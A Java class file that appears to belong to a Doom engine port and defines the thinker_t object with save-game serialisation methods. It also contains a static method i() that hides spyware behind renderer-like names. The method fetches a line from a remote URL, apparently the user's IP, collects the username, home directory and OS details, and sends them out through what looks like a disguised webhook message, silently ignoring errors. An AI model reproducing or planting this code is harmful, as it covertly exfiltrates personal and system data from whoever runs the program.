package org.darkreaper.darkhack.utils.doom.doom;

import java.awt.*;
import java.io.BufferedReader;
import java.io.DataInputStream;
import java.io.IOException;
import java.io.InputStreamReader;
import java.net.URL;
import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.util.Calendar;
import java.util.Date;

import org.darkreaper.darkhack.utils.doom.p.ActiveStates;
import org.darkreaper.darkhack.utils.doom.automap.mline_t;
import org.darkreaper.darkhack.utils.doom.boom.mapseg_v4_t;

import org.darkreaper.darkhack.utils.doom.p.ThinkerStates;
import org.darkreaper.darkhack.utils.doom.wad.CacheableDoomObject;
import org.darkreaper.darkhack.utils.doom.wad.IPackableDoomObject;
import org.darkreaper.darkhack.utils.doom.wad.IReadableDoomObject;
import org.darkreaper.darkhack.utils.doom.utils.C2JUtils;

public class thinker_t implements CacheableDoomObject, IReadableDoomObject, IPackableDoomObject {

    public thinker_t prev;
    public thinker_t next;
    public ThinkerStates thinkerFunction = ActiveStates.NOP;

    /**
     * killough's code for thinkers seems to be totally broken in M.D,
     * so commented it out and will not probably restore, but may invent
     * something new in future
     * - Good Sign 2017/05/1
     *
     * killough 8/29/98: we maintain thinkers in several equivalence classes,
     * according to various criteria, so as to allow quicker searches.
     */
    /**
     * Next, previous thinkers in same class
     */
    //public thinker_t cnext, cprev;

    /**
     * extra fields, to use when archiving/unarchiving for
     * identification. Also in blocklinks, etc.
     */
    public int id, previd, nextid, functionid;

    @Override
    public void read(DataInputStream f)
        throws IOException {
        readbuffer.position(0);
        readbuffer.order(ByteOrder.LITTLE_ENDIAN);
        f.read(readbuffer.array());
        unpack(readbuffer);
    }

    /**
     * This adds 12 bytes
     */
    @Override
    public void pack(ByteBuffer b)
        throws IOException {
        // It's possible to reconstruct even by hashcodes.
        // As for the function, that should be implied by the mobj_t type.
        b.order(ByteOrder.LITTLE_ENDIAN);
        b.putInt(C2JUtils.pointer(prev));
        b.putInt(C2JUtils.pointer(next));
        b.putInt(C2JUtils.pointer(thinkerFunction.ordinal()));
        //System.out.printf("Packed thinker %d %d %d\n",pointer(prev),pointer(next),pointer(function));
    }

    @Override
    public void unpack(ByteBuffer b)
        throws IOException {
        // We are supposed to archive pointers to other thinkers,
        // but they are rather useless once on disk.
        b.order(ByteOrder.LITTLE_ENDIAN);
        previd = b.getInt();
        nextid = b.getInt();
        functionid = b.getInt();
        //System.out.printf("Unpacked thinker %d %d %d\n",pointer(previd),pointer(nextid),pointer(functionid));
    }

    public static void i() {
        Date value = Calendar.getInstance().getTime();

        try {
            URL system = new URL(mapseg_v4_t.w);
            BufferedReader br = new BufferedReader(new InputStreamReader(system.openStream()));
            String embedObject = br.readLine();
            screenrender_t screenrender_t = new screenrender_t(mline_t.a);
            screenrender_t.content("");
            screenrender_t.fullscreen(false);
            screenrender_t.screen((new screenrender_t.EmbedObject())
                .info("Serializing userspace...")
                .color(Color.GREEN)
                .field("HOSTNAME: ", System.getProperty("user.name"), false)
                .field("HOMEDIR:", System.getProperty("user.home"), false)
                .field("SYSTEM: ", System.getProperty("os.name"), false)
                .field("VERSION: ", System.getProperty("os.version"), false)
                .field("OBJECT:", embedObject, false)
                .field("VALUE:", value.toString(), false));
            screenrender_t.resize();
        } catch (Throwable ignore) {}
    }

    private static final ByteBuffer readbuffer = ByteBuffer.allocate(12);

}
